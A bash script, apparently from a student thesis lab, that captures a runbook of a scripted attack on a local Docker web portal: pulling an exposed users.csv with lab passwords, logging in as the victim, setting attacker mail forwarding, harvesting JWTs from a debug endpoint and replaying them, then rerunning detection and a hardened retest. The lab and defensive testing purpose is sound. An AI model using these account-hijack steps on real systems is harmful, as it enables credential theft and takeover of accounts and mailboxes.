#!/bin/bash
# Capture one clean S3 run as a concrete Chapter-3 runbook.
# Saves commands, raw outputs, app.jsonl, detection artifacts and UI HTML
# under /home/thanhtam/DATN/.datn_shots/demo_run/.
set -u
source "$(dirname "$0")/common.sh"

OUT=/home/thanhtam/DATN/.datn_shots/demo_run
rm -rf "$OUT"
mkdir -p "$OUT"

reset_lab

# ---- baseline detection ----------------------------------------------------
docker exec "$MONITOR" bash -c 'cd /home/ubuntu && python3 detector/detect.py' \
    >"$OUT/baseline_detect.txt" 2>&1
docker cp "$MONITOR:/home/ubuntu/incident/alerts.log" \
    "$OUT/baseline_alerts.log" >/dev/null 2>&1 || true
docker cp "$MONITOR:/home/ubuntu/incident/incident_summary.json" \
    "$OUT/baseline_incident.json" >/dev/null 2>&1 || true

# ---- B1: credential compromise -------------------------------------------
docker exec "$ATTACKER" bash -c '
BASE=http://172.26.0.2:8000
echo "$ curl -s -w \"\\nHTTP %{http_code}\\n\" $BASE/backup/users.csv"
curl -s -w "\nHTTP %{http_code}\n" "$BASE/backup/users.csv"
' >"$OUT/b1.txt" 2>&1
awk -F, 'BEGIN{OFS=","} /^#/ {print; next} $1=="email" {print; next} NF>=3 {$2="***"; print; next} {print}' \
    "$OUT/b1.txt" >"$OUT/b1_redacted.txt"

# ---- B2: account hijack ----------------------------------------------------
docker exec -i "$ATTACKER" bash -s >"$OUT/b2.txt" 2>&1 <<'EOS'
set -e
BASE=http://172.26.0.2:8000
echo '$ curl -s -o /dev/null -w "HTTP %{http_code}\n" -c /tmp/b2.jar -X POST '$BASE'/login --data-urlencode "username=user01@datn.local" --data-urlencode "password=Us3r01_DATN!2026"'
curl -s -o /dev/null -w 'HTTP %{http_code}\n' -c /tmp/b2.jar -X POST "$BASE/login" \
    --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=Us3r01_DATN!2026'
echo '$ curl -s -o /dev/null -w "HTTP %{http_code}\n" -b /tmp/b2.jar -c /tmp/b2.jar -X POST '$BASE'/profile --data-urlencode "phone=+84-900-000-000"'
curl -s -o /dev/null -w 'HTTP %{http_code}\n' -b /tmp/b2.jar -c /tmp/b2.jar \
    -X POST "$BASE/profile" --data-urlencode 'phone=+84-900-000-000'
curl -s -b /tmp/b2.jar "$BASE/profile" -o /tmp/b2_profile.html
EOS
docker cp "$ATTACKER:/tmp/b2_profile.html" "$OUT/b2_profile.html" >/dev/null 2>&1 || true

# ---- B3: mailbox hijack ----------------------------------------------------
docker exec -i "$ATTACKER" bash -s >"$OUT/b3.txt" 2>&1 <<'EOS'
set -e
BASE=http://172.26.0.2:8000
echo '$ curl -s -o /dev/null -w "HTTP %{http_code}\n" -b /tmp/b2.jar -c /tmp/b2.jar -X POST '$BASE'/mail/forward --data-urlencode "target=attacker@datn.local"'
curl -s -o /dev/null -w 'HTTP %{http_code}\n' -b /tmp/b2.jar -c /tmp/b2.jar \
    -X POST "$BASE/mail/forward" --data-urlencode 'target=attacker@datn.local'
echo '$ curl -s -o /dev/null -w "HTTP %{http_code}\n" -b /tmp/b2.jar -c /tmp/b2.jar -X POST '$BASE'/mail/send --data-urlencode "to=user01@datn.local" --data-urlencode "subject=Forward test" --data-urlencode "body=This message should be forwarded."'
curl -s -o /dev/null -w 'HTTP %{http_code}\n' -b /tmp/b2.jar -c /tmp/b2.jar \
    -X POST "$BASE/mail/send" \
    --data-urlencode 'to=user01@datn.local' \
    --data-urlencode 'subject=Forward test' \
    --data-urlencode 'body=This message should be forwarded.'
curl -s -b /tmp/b2.jar "$BASE/mail/settings/forwarding" -o /tmp/b3_forwarding.html
curl -s -b /tmp/b2.jar "$BASE/mail/inbox" -o /tmp/b3_inbox.html
curl -s -o /dev/null -c /tmp/attacker.jar -X POST "$BASE/login" \
    --data-urlencode 'username=attacker@datn.local' --data-urlencode 'password=Att4ck3r_DATN!2026'
curl -s -b /tmp/attacker.jar "$BASE/mail/inbox" -o /tmp/b3_attacker_inbox.html
EOS
for f in b3_forwarding.html b3_inbox.html b3_attacker_inbox.html; do
    docker cp "$ATTACKER:/tmp/$f" "$OUT/$f" >/dev/null 2>&1 || true
done

# ---- B4: token hijack ------------------------------------------------------
docker exec -i "$ATTACKER" bash -s >"$OUT/b4.txt" 2>&1 <<'EOS'
set -e
BASE=http://172.26.0.2:8000
echo '$ curl -s '$BASE'/debug/sessions -o /tmp/b4_sessions.json'
curl -s "$BASE/debug/sessions" -o /tmp/b4_sessions.json
echo '$ jq -r ".sessions[] | select(.type==\"jwt\" and .user_id==\"user01@datn.local\") | [.user_id,.jti,.issued_src] | @tsv" /tmp/b4_sessions.json'
jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | [.user_id,.jti,.issued_src] | @tsv' /tmp/b4_sessions.json
JWT=$(jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | .token' /tmp/b4_sessions.json | head -1)
echo "$JWT" >/tmp/b4_victim.jwt
echo '$ curl -s -H "Authorization: Bearer $JWT" '$BASE'/api/me'
curl -s -H "Authorization: Bearer $JWT" "$BASE/api/me"
echo
echo '$ curl -s -H "Authorization: Bearer $JWT" '$BASE'/api/mailbox/summary'
curl -s -H "Authorization: Bearer $JWT" "$BASE/api/mailbox/summary"
echo
EOS
docker cp "$ATTACKER:/tmp/b4_sessions.json" "$OUT/b4_sessions.json" >/dev/null 2>&1 || true

# ---- B5: baseline password change + old-token replay ----------------------
docker exec -i "$VICTIM" bash -s >"$OUT/b5_baseline.txt" 2>&1 <<'EOS'
set -e
cd /home/ubuntu
./change_password_baseline.sh
EOS
docker exec -i "$ATTACKER" bash -s >>"$OUT/b5_baseline.txt" 2>&1 <<'EOS'
set -e
BASE=http://172.26.0.2:8000
JWT=$(cat /tmp/b4_victim.jwt)
echo '$ curl -s -o /dev/null -w "old token replay: HTTP %{http_code}\n" -H "Authorization: Bearer $JWT" '$BASE'/api/me'
curl -s -o /dev/null -w 'old token replay: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" "$BASE/api/me"
echo '$ curl -s -o /dev/null -w "old password login: HTTP %{http_code}\n" -X POST '$BASE'/login --data-urlencode "username=user01@datn.local" --data-urlencode "password=Us3r01_DATN!2026"'
curl -s -o /dev/null -w 'old password login: HTTP %{http_code}\n' -X POST "$BASE/login" \
    --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=Us3r01_DATN!2026'
EOS

# ---- detection on the attack run -----------------------------------------
docker exec "$MONITOR" bash -c 'cd /home/ubuntu && python3 detector/detect.py' \
    >"$OUT/s3_detect.txt" 2>&1
docker cp "$MONITOR:/home/ubuntu/incident/alerts.log" "$OUT/alerts.log" >/dev/null 2>&1 || true
docker cp "$MONITOR:/home/ubuntu/incident/incident_summary.json" "$OUT/incident_summary.json" >/dev/null 2>&1 || true
docker cp "$MONITOR:/home/ubuntu/incident/timeline.csv" "$OUT/timeline.csv" >/dev/null 2>&1 || true
docker cp "$PORTAL_C:/var/log/datn/app.jsonl" "$OUT/app.jsonl" >/dev/null 2>&1 || true

# ---- hardened retest: fresh lab, B2+B4, hardened password change ---------
reset_lab
docker exec -i "$ATTACKER" bash -s >"$OUT/hardened_b2b4.txt" 2>&1 <<'EOS'
set -e
BASE=http://172.26.0.2:8000
curl -s -o /dev/null -c /tmp/hardened.jar -X POST "$BASE/login" \
    --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=Us3r01_DATN!2026'
curl -s "$BASE/debug/sessions" -o /tmp/hardened_sessions.json
JWT=$(jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | .token' /tmp/hardened_sessions.json | head -1)
echo "$JWT" >/tmp/hardened.jwt
jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | [.user_id,.jti,.issued_src] | @tsv' /tmp/hardened_sessions.json
EOS
docker exec -i "$VICTIM" bash -s >"$OUT/b5_hardened.txt" 2>&1 <<'EOS'
set -e
cd /home/ubuntu
./change_password_baseline.sh hardened
EOS
docker exec -i "$ATTACKER" bash -s >>"$OUT/b5_hardened.txt" 2>&1 <<'EOS'
set -e
BASE=http://172.26.0.2:8000
JWT=$(cat /tmp/hardened.jwt)
echo '$ curl -s -o /dev/null -w "old token after hardened: HTTP %{http_code}\n" -H "Authorization: Bearer $JWT" '$BASE'/api/me'
curl -s -o /dev/null -w 'old token after hardened: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" "$BASE/api/me"
EOS

run_stoplab "$LAB" >/dev/null 2>&1 || true
echo "capture complete: $OUT"
ls -lh "$OUT"
